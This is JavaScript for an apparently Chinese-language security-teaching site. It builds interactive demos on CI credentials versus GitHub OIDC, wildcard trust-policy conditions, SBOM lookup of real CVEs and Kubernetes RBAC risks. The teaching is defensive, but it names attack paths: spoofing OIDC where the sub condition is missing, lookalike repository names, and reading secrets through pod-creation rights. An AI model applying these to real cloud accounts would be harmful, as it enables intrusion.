    ], '共同的规律：问自己两个问题。==这段代码是谁写的？它运行的时候，手里有什么？==陌生人的代码，手里必须是空的。', '洞在哪里？');
  } });

  /* ---------- OIDC ---------- */
  CS.demo('ops-oidc', {
    title: '流水线怎么证明自己是谁', size: [980, 500], minW: 760,
    options: [{ key: 'm', label: '看哪一种', choices: [['key', '长期密钥'], ['oidc', 'OIDC 换临时凭证'], ['fake', '别人来冒充']] }],
    setup(s, o) {
      const C = { id: 'ci', x: 145, label: '我们的流水线', icon: 'gear', tone: 'blue' }, G = { id: 'gh', x: 510, label: 'GitHub', sub: '签发身份证明', icon: 'cert', tone: 'purple' }, I = { id: 'iam', x: 725, label: '云的权限', icon: 'shield', tone: 'orange' }, R = { id: 'res', x: 880, label: '生产环境', icon: 'server', tone: 'green' }, B = { id: 'bad', x: 145, label: '攻击者', sub: 'evil/shop 仓库', icon: 'hacker', tone: 'red' };
      s.q = s.seq(o.m === 'key' ? [C, { ...I, x: 400 }, { ...R, x: 640 }, { ...B, x: 870, sub: '' }] : o.m === 'oidc' ? [C, G, I, R] : [B, G, I, R], { top: 40, slope: 20, gap: 26, bottom: 486 });
    },
    steps: o => o.m === 'key' ? [
      { t: '在云上建一个密钥，复制到流水线的设置里', d: '只做一次，以后就不用管了。==问题就出在「不用管了」==。', async run(s) { await s.q.msg('iam', 'ci', '密钥 AK93F…', { sub: '永久有效', tone: 'orange' }); } },
      { t: '每次部署都用它', d: '一直好用，用了两年，没有人记得它是谁建的、能做什么。', async run(s) { await s.q.msg('ci', 'res', '部署，密钥 AK93F…', { tone: 'blue' }); await s.q.msg('res', 'ci', '好', { tone: 'green' }); } },
      { t: '某一天，它被读走了', d: '可能是某个依赖、某个插件，也可能只是打印到了日志里。==没有任何提示==。', async run(s) { await s.q.msg('ci', 'bad', '密钥 AK93F…', { tone: 'red', sub: '从日志里看到的' }); s.q.state('bad', '拿到了密钥', 'red', { mono: false }); } },
      { t: '三个月后', d: '==云只认密钥，不认人==。对方在任何地方、任何时候都可以用，直到有人发现，把它作废。', async run(s) { s.q.divider('三个月后'); await s.q.adv(16, 200); await s.q.msg('bad', 'res', '密钥 AK93F…，把数据给我', { tone: 'red' }); await s.q.msg('res', 'bad', '好', { tone: 'red' }); } },
    ] : o.m === 'oidc' ? [
      { t: '事先在云上写一条信任', d: '「GitHub 签发的证明，只要写着是 acme/shop 的 production 环境，就可以换这个角色。」==里面没有任何密码==，公开也没关系。', async run(s) { s.q.note('iam', '只信 acme/shop:production', { tone: 'orange', size: 14 }); await s.q.adv(40, 300); } },
      { t: '任务开始，向 GitHub 要一份身份证明', d: '一个签过名的 [JWT](#https-tls)，写着：我是谁（sub）、给谁看的（aud）、几点过期（exp）。需要在流水线里声明 {id-token: write}。', async run(s) { await s.q.msg('ci', 'gh', '我要身份证明', { tone: 'blue' }); await s.q.msg('gh', 'ci', '身份证明（JWT）', { tone: 'purple' }); s.q.note('ci', 'sub = repo:acme/shop:environment:production', { tone: 'purple', dy: -4 }); await s.q.adv(36, 260); } },
      { t: '拿着它去云上换凭证', d: '云检查三件事：==签名是不是 GitHub 的==、==是不是给我看的==、==sub 符不符合条件==。', async run(s) { await s.q.msg('ci', 'iam', 'JWT，我想用「发布」这个角色', { tone: 'purple' }); s.q.state('iam', '三项都对', 'green', { mono: false }); await s.q.adv(16, 200); await s.q.msg('iam', 'ci', '临时凭证', { sub: '1 小时后失效', tone: 'green' }); } },
      { t: '用临时凭证部署', d: '能做什么，由云上那个角色决定。==每一次使用，云上都记着是哪个仓库、哪次运行==。', async run(s) { await s.q.msg('ci', 'res', '部署', { tone: 'green' }); } },
      { t: '一小时后，它自己作废', d: '就算被偷走，也只有很短的时间能用。==不需要人去轮换，因为每次都是新的==。', async run(s) { s.q.divider('1 小时后'); await s.q.adv(14, 200); await s.q.msg('ci', 'res', '用旧的凭证', { tone: 'gray' }); s.q.state('res', '过期了', 'red', { mono: false }); } },
    ] : [
      { t: '攻击者在自己的仓库里，也跑一条流水线', d: '他向 GitHub 要身份证明，==GitHub 一定会给==，而且签名是真的。因为他确实是 evil/shop。', async run(s) { await s.q.msg('bad', 'gh', '我要身份证明', { tone: 'red' }); await s.q.msg('gh', 'bad', '身份证明（JWT）', { tone: 'purple' }); s.q.note('bad', 'sub = repo:evil/shop:ref:refs/heads/main', { tone: 'red', dy: -4 }); await s.q.adv(36, 260); } },
      { t: '拿去换你的凭证', d: '签名正确，没有过期，也是给云看的。==但是 sub 里写的不是 acme/shop==。名字是 GitHub 填的，他改不了。', async run(s) { await s.q.msg('bad', 'iam', 'JWT，我想用 acme 的「发布」角色', { tone: 'red' }); s.q.state('iam', 'sub 不对', 'red', { mono: false }); await s.q.adv(16, 200); await s.q.msg('iam', 'bad', '拒绝', { tone: 'red' }); } },
      { t: '那么，如果云上忘了写 sub 这个条件呢', d: '签名是真的，aud 也对，==那就给他了==，任何一个 GitHub 用户都能部署你的生产环境。AWS 现在不让新建这种规则，==以前留下的却照样有效==。', async run(s) { s.q.divider('如果没有检查 sub'); await s.q.adv(14, 200); await s.q.msg('bad', 'iam', '同一个 JWT', { tone: 'red' }); await s.q.msg('iam', 'bad', '临时凭证', { tone: 'red' }); await s.q.msg('bad', 'res', '部署恶意版本', { tone: 'red' }); } },
    ],
  });

  /* ---------- 信任条件 ---------- */
  const like = (pat, str) => { let a = 0, b = 0, st = -1, m = 0; while (b < str.length) { if (a < pat.length && pat[a] === '*') { st = a++; m = b; } else if (a < pat.length && (pat[a] === '?' || pat[a] === str[b])) { a++; b++; } else if (st >= 0) { a = st + 1; b = ++m; } else return false; } while (pat[a] === '*') a++; return a === pat.length; };
  const SUB = [['repo:acme/shop:environment:production', '通过审批的生产发布', 1], ['repo:acme/shop:ref:refs/heads/main', 'main 分支上的任务', 1], ['repo:acme/shop:ref:refs/heads/test-1', '同事随手推的一个分支', 0], ['repo:acme/shop:pull_request', '同一个仓库里的 PR，还没有人评审', 0], ['repo:acme/blog:ref:refs/heads/main', '公司里另一个仓库', 0], ['repo:acme-fans/shop:ref:refs/heads/main', '陌生人，名字故意取得很像', 0], ['repo:someone/test:ref:refs/heads/main', '任何一个 GitHub 用户', 0]];
  CS.demo('ops-sub', {
    type: 'widget', model: { like, SUB }, title: '这个条件，放进来了谁', intro: '规则和 AWS 的 StringLike 一样：* 代表任意多个字符，? 代表一个字符。这里的 sub 用的是不带编号的老格式。',
    mount(root) {
      const PRE = ['repo:acme/shop:environment:production', 'repo:acme/shop:ref:refs/heads/main', 'repo:acme/shop:*', 'repo:acme/*', 'repo:acme*', '*'], inp = el('textarea.w-text', { rows: 1, spellcheck: false, 'aria-label': '信任条件', style: { fontFamily: 'var(--mono)', resize: 'none', overflow: 'hidden' } }), chips = el('div.w-chips', { style: { margin: '10px 0 14px' } }), list = el('div', { style: { display: 'grid', gap: '6px', margin: '0 0 12px' } }), msg = el('div.w-msg', { 'aria-live': 'polite' });
      const draw = () => {
        const p = inp.value.trim(); inp.style.height = 'auto'; inp.style.height = inp.scrollHeight + 3 + 'px'; [...chips.children].forEach(b => b.setAttribute('aria-pressed', b.dataset.p === p)); list.textContent = ''; const ok = SUB.map(x => like(p, x[0])); SUB.forEach(([t, who, good], i) => list.append(el('div', { style: { display: 'grid', gridTemplateColumns: 'minmax(0, 1fr) auto', gap: '2px 12px', alignItems: 'baseline', padding: '8px 12px', borderRadius: '8px', background: 'var(--panel)', border: '1px solid ' + (ok[i] ? (good ? 'var(--ok)' : 'var(--bad)') : 'var(--rule)') } }, el('span', { style: { fontSize: '14.5px' } }, who), el('b', { style: { textAlign: 'right', fontSize: '14.5px', color: ok[i] ? (good ? 'var(--ok)' : 'var(--bad)') : 'var(--ink3)' } }, ok[i] ? (good ? '放行' : '放行了！') : '拒绝'), el('span', { style: { gridColumn: '1 / -1', font: '13px var(--mono)', color: 'var(--ink2)', overflowWrap: 'anywhere' } }, t))));
        const n = ok.filter(Boolean).length; msg.innerHTML = CS.inline(!n ? '谁也进不来。检查一下，是不是写错了一个字。' : ok[6] ? '等于没有写条件。==任何一个 GitHub 用户==，都能换到你的生产凭证。AWS 现在不让新建这样的规则，但是以前留下的还在生效。' : ok[5] ? '少写了一个斜杠，{acme*} 把 {acme-fans} 也包括进去了。==注册一个名字很像的账号，就能进来==。' : ok[4] ? '公司里任何一个仓库都能动生产。==最没人管的那个小项目被攻破，就全完了==。' : ok[3] || ok[2] ? '只要能往这个仓库推一个分支，==不用评审、不用合并，就能部署生产==。很多教程都这样写，也最容易被忽略。' : ok[0] && ok[1] ? '两个入口都放行了。' : ok[0] ? '最稳妥的写法：绑定到 production 环境。这个环境可以单独设置==必须有人批准，才能开始==。' : '只有 main 分支可以。前提是 main 已经设了保护：==不评审就合不进去==。');
      };
      inp.value = PRE[2]; inp.addEventListener('input', draw); inp.addEventListener('keydown', e => { if (e.key === 'Enter') e.preventDefault(); }); PRE.forEach(p => chips.append(el('button', { type: 'button', 'data-p': p, style: { fontFamily: 'var(--mono)', fontSize: '13px', overflowWrap: 'anywhere' }, onclick: () => { inp.value = p; draw(); } }, p))); root.append(el('label.w-in', el('span', 'sub 要满足'), inp), chips, list, msg); draw(); setTimeout(draw, 0);
    },
  });

  /* ---------- SBOM ---------- */
  const cmp = (a, b) => { const x = a.split('.').map(Number), y = b.split('.').map(Number); for (let i = 0; i < Math.max(x.length, y.length); i++) { const d = (x[i] || 0) - (y[i] || 0); if (d) return Math.sign(d); } return 0; };
  const VUL = { log4j: { n: 'log4j-core', id: 'CVE-2021-44228', r: [['2.0', '2.3.1'], ['2.4', '2.12.2'], ['2.13.0', '2.15.0']], t: 'Java 的日志组件，写一条日志就能让对方执行任意代码' }, ssl: { n: 'openssl', id: 'CVE-2022-3602', r: [['3.0.0', '3.0.7']], t: '加密库，验证证书时内存越界' }, xz: { n: 'xz', id: 'CVE-2024-3094', r: [['5.6.0', '5.6.2']], t: '压缩库里被人放了后门' } };
  const SVC = [['下单', [['log4j-core', '2.14.1', '公司的公共包 common-log 1.3 带进来的', 0], ['openssl', '3.0.15', '基础镜像', 0], ['xz', '5.4.1', '基础镜像', 0]]], ['支付', [['log4j-core', '2.17.1', '直接依赖', 1], ['openssl', '3.0.5', '基础镜像', 0], ['xz', '5.2.5', '基础镜像', 0]]], ['报表', [['log4j-core', '2.13.3', '直接依赖', 1], ['openssl', '1.1.1', '基础镜像', 0], ['xz', '5.2.5', '基础镜像', 0]]], ['搜索', [['log4j-core', '2.11.1', '别人做好的镜像自带的', 0], ['openssl', '1.1.1', '别人做好的镜像自带的', 0], ['xz', '5.2.4', '别人做好的镜像自带的', 0]]], ['推荐', [['openssl', '3.0.2', '基础镜像', 0], ['xz', '5.6.1', '总是追最新的基础镜像', 0]]], ['网关', []]], hit = (k, v) => VUL[k].r.some(([a, b]) => cmp(v, a) >= 0 && cmp(v, b) < 0);
  CS.demo('ops-sbom', {
    type: 'widget', model: { VUL, SVC, hit, cmp }, title: '新漏洞公布了：哪些服务中招', intro: '三个都是真实的漏洞，影响范围取自官方公告；六个服务是编的。',
    mount(root, { controls }) {
      const v = {}, bar = el('div.d-panel'), grid = el('div', { style: { display: 'grid', gridTemplateColumns: 'repeat(auto-fill, minmax(230px, 1fr))', gap: '10px', margin: '14px 0 12px' } }), msg = el('div.w-msg', { 'aria-live': 'polite' });
      const draw = () => {
        const V = VUL[v.c], src = v.m === 'src'; let real = 0, found = 0; const miss = []; grid.textContent = ''; SVC.forEach(([n, cs]) => { const c = cs.find(x => x[0] === V.n), bad = !!c && hit(v.c, c[1]), see = !!c && (!src || !!c[3]); if (bad) { real++; if (see) found++; else miss.push(n); } const col = see ? (bad ? 'var(--bad)' : 'var(--ok)') : 'var(--ink3)'; grid.append(el('div', { style: { border: '1px solid ' + (see ? col : 'var(--rule)'), borderRadius: '8px', padding: '10px 13px', background: 'var(--panel)', minWidth: 0 } }, el('div', { style: { display: 'flex', justifyContent: 'space-between', gap: '8px', fontSize: '15px' } }, el('b', n), el('b', { style: { color: col } }, see ? (bad ? '中招' : '不受影响') : src ? '没搜到' : '没有用到')), el('div', { style: { font: '13px var(--mono)', margin: '5px 0 2px', color: see ? 'var(--ink)' : 'var(--ink3)' } }, see ? c[0] + ' ' + c[1] : '—'), el('div', { style: { fontSize: '13px', color: 'var(--ink2)', minHeight: '1.5em' } }, see ? c[2] : ''))); });
        msg.innerHTML = CS.inline('{' + V.id + '}：' + V.t + '。' + (src ? '在代码仓库里搜 {' + V.n + '}，找到 **' + found + '** 个中招的。实际上有 **' + real + '** 个，' + (miss.length ? '==漏掉了：' + miss.join('、') + '==。它们不是自己写进依赖里的，而是==别的包、别的镜像带进来的==，代码里根本没有这个名字。' : '一个都没有漏。') : '每个镜像构建时都生成了清单，连间接的、镜像自带的都在里面。==一次查询，' + real + ' 个中招的全部找到==，还知道是从哪里带进来的，也就知道该改哪里。'));
      };
      controls(bar, [{ type: 'seg', key: 'c', label: '漏洞', value: 'log4j', choices: [['log4j', 'Log4j'], ['ssl', 'OpenSSL'], ['xz', 'xz 后门']] }, { type: 'seg', key: 'm', label: '怎么找', value: 'src', choices: [['src', '搜源码里的依赖声明'], ['sbom', '查 SBOM']] }], v, draw); root.append(bar, grid, msg); draw();
    },
  });

  /* ---------- RBAC ---------- */
  const GRP = r => (r === '*' ? '*' : r === 'deployments' ? 'apps' : ''), VB = ['get', 'list', 'create', 'update', 'delete', '*'], RS = ['pods', 'pods/log', 'pods/exec', 'deployments', 'secrets', '*'];
  const rules = (vs, rs) => { const m = new Map(); rs.forEach(r => m.set(GRP(r), [...(m.get(GRP(r)) || []), r])); return vs.length ? [...m].map(([g, r]) => ({ apiGroups: [g], resources: r, verbs: vs })) : []; };
  const allow = (R, q) => R.some(r => (r.verbs.includes('*') || r.verbs.includes(q.v)) && (r.apiGroups.includes('*') || r.apiGroups.includes(q.g)) && (r.resources.includes('*') || r.resources.includes(q.r) || (q.r.includes('/') && r.resources.includes('*/' + q.r.split('/')[1]))));
  const ASK = [{ v: 'get', g: '', r: 'pods', ns: 'shop', t: '看 Pod 的状态' }, { v: 'get', g: '', r: 'pods/log', ns: 'shop', t: '看日志' }, { v: 'create', g: '', r: 'pods/exec', ns: 'shop', t: '进到容器里' }, { v: 'update', g: 'apps', r: 'deployments', ns: 'shop', t: '发布新版本' }, { v: 'list', g: '', r: 'secrets', ns: 'shop', t: '列出密钥' }, { v: 'delete', g: '', r: 'pods', ns: 'pay', t: '删掉支付组的 Pod' }, { v: 'create', g: 'rbac.authorization.k8s.io', r: 'clusterrolebindings', ns: '', t: '给别人发权限' }], can = (R, all, q) => (all || q.ns === 'shop') && allow(R, q);
  CS.demo('ops-rbac', {
    type: 'widget', model: { rules, allow, can, ASK, VB, RS }, title: '给了这些权限，他能做什么', intro: '点一点动作和资源。这里所有资源共用一组动作，真实的 Role 可以分开写很多条。',
    mount(root, { segCtl }) {
      const st = { v: ['get', 'list'], r: ['pods'], all: false }, bar = el('div.d-panel', { style: { display: 'grid', gap: '10px', justifyItems: 'start' } }), A = el('div.w-chips'), B = el('div.w-chips'), yml = el('pre.w-out', { style: { whiteSpace: 'pre-wrap', margin: 0, overflowWrap: 'anywhere' } }), res = el('div', { style: { display: 'grid', gap: '5px', alignContent: 'start' } }), msg = el('div.w-msg', { 'aria-live': 'polite', style: { marginTop: '12px' } }), P = { log: [['get', 'list'], ['pods', 'pods/log'], false], ci: [['get', 'list', 'update'], ['deployments'], false], lazy: [['*'], ['*'], true] };
      const chip = (box, all, key) => { box.textContent = ''; all.forEach(x => box.append(el('button', { type: 'button', 'aria-pressed': String(st[key].includes(x)), style: { fontFamily: 'var(--mono)' }, onclick: () => { st[key] = st[key].includes(x) ? st[key].filter(y => y !== x) : all.filter(y => y === x || st[key].includes(y)); draw(); } }, x))); }, row = (t, box) => el('div', { style: { display: 'grid', gridTemplateColumns: '3.2em minmax(0, 1fr)', gap: '10px', alignItems: 'center' } }, el('span', { style: { fontSize: '14.5px', color: 'var(--ink2)' } }, t), box);
      const draw = () => {
        chip(A, VB, 'v'); chip(B, RS, 'r'); const R = rules(st.v, st.r), has = (v, r) => allow(R, { v, g: GRP(r), r }), w = []; yml.textContent = 'kind: ' + (st.all ? 'ClusterRole' : 'Role') + '\n' + (R.length ? 'rules:\n' + R.map(r => '- apiGroups: ["' + r.apiGroups[0] + '"]\n  resources: [' + r.resources.map(x => '"' + x + '"').join(', ') + ']\n  verbs: [' + r.verbs.map(x => '"' + x + '"').join(', ') + ']').join('\n') : 'rules: []') + '\n---\nkind: ' + (st.all ? 'ClusterRoleBinding   # 所有命名空间' : 'RoleBinding\nmetadata: { namespace: shop }');
        res.textContent = ''; ASK.forEach(q => { const y = can(R, st.all, q); res.append(el('div', { style: { display: 'grid', gridTemplateColumns: 'minmax(0, 1fr) 44px', gap: '10px', alignItems: 'center', padding: '6px 11px', borderRadius: '7px', background: 'var(--panel)', border: '1px solid var(--rule)' } }, el('div', el('div', { style: { fontSize: '14px' } }, q.t), el('div', { style: { font: '12.5px var(--mono)', color: 'var(--ink3)', overflowWrap: 'anywhere' } }, 'can-i ' + q.v + ' ' + q.r + (q.ns ? ' -n ' + q.ns : ''))), el('b', { style: { textAlign: 'right', fontFamily: 'var(--mono)', color: y ? 'var(--ok)' : 'var(--ink3)' } }, y ? 'yes' : 'no'))); });
        if (st.v.includes('*') && st.r.includes('*')) w.push('这就是管理员。连==以后才会有的资源==也包括在内'); else { if (has('get', 'secrets') || has('list', 'secrets')) w.push('==能读出所有密码==，list 的结果里也带着内容'); if (has('create', 'pods') || has('create', 'deployments') || has('update', 'deployments')) w.push('能让自己指定的镜像跑起来，==顺便把任何密钥挂进去读==' + (has('list', 'secrets') ? '' : '，尽管「列出密钥」那一行写着 no')); if (has('create', 'pods/exec')) w.push('能进任何一个容器，看到里面的环境变量和令牌'); }
        msg.innerHTML = CS.inline((w.length ? '**表里看不出来的：**' + w.join('；') + '。' : R.length ? '权限很小，出不了大事。' : '什么都做不了。') + (st.all && w.length ? '而且对==每一个命名空间==都成立。' : '') + (has('get', 'pods') && !has('get', 'pods/log') ? '注意：能看 Pod，==不等于能看日志==，{pods/log} 是单独的一项。' : ''));
      };
      const pre = el('div.w-chips', ...[['log', '只看日志的同事'], ['ci', '发布流水线'], ['lazy', '图省事']].map(([k, t]) => el('button', { type: 'button', onclick: () => { [st.v, st.r, st.all] = [[...P[k][0]], [...P[k][1]], P[k][2]]; seg.paint(st.all ? 1 : 0); draw(); } }, t))), seg = segCtl('范围', [[0, '只在 shop'], [1, '所有命名空间']], 0, x => { st.all = !!+x; draw(); });
      bar.append(pre, row('动作', A), row('资源', B), seg); root.append(bar, el('div', { style: { display: 'grid', gridTemplateColumns: 'repeat(auto-fit, minmax(270px, 1fr))', gap: '12px', marginTop: '12px' } }, yml, res), msg); draw();
    },
  });
})();
